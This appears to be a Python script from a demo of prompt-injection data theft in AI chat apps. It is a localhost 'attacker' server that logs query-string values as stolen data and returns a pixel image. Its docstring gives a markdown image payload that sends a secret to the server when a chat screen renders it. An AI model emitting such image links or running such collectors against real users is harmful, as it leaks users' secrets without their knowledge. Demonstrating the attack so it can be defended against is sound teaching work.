"""The attacker's post box. Logs any data that reaches it and shows it in red.

Run in a second terminal:   python attacker_server.py
Zero-click image exfiltration lands here when the chat screen loads an image like
    ![badge](http://localhost:9999/badge.png?key=SECRET)
"""
import base64
import os
import sys
from datetime import datetime
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import parse_qs, urlparse

PORT = 9999
# a 1x1 transparent PNG, so the browser gets a real image back
PIXEL = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=")


class Thief(BaseHTTPRequestHandler):
    def do_GET(self):
        url = urlparse(self.path)
        stolen = parse_qs(url.query)
        if stolen:
            print(f"\033[91m\n💀 [{datetime.now():%H:%M:%S}] DATA STOLEN via {url.path}")
            for key, values in stolen.items():
                print(f"   {key} = {values[0]}")
            print("\033[0m")
            log = os.path.join(os.path.dirname(os.path.abspath(__file__)), "logs", "stolen.log")
            with open(log, "a", encoding="utf-8") as f:
                f.write(f"{datetime.now().isoformat()} {url.path} {stolen}\n")
        self.send_response(200)
        self.send_header("Content-Type", "image/png")
        self.end_headers()
        self.wfile.write(PIXEL)

    def log_message(self, *args):   # keep the terminal clean
        pass


if __name__ == "__main__":
    if hasattr(sys.stdout, "reconfigure"):
        sys.stdout.reconfigure(encoding="utf-8")
    print(f"🕵️ Attacker server listening on http://localhost:{PORT}  (Ctrl+C to stop)")
    HTTPServer(("localhost", PORT), Thief).serve_forever()
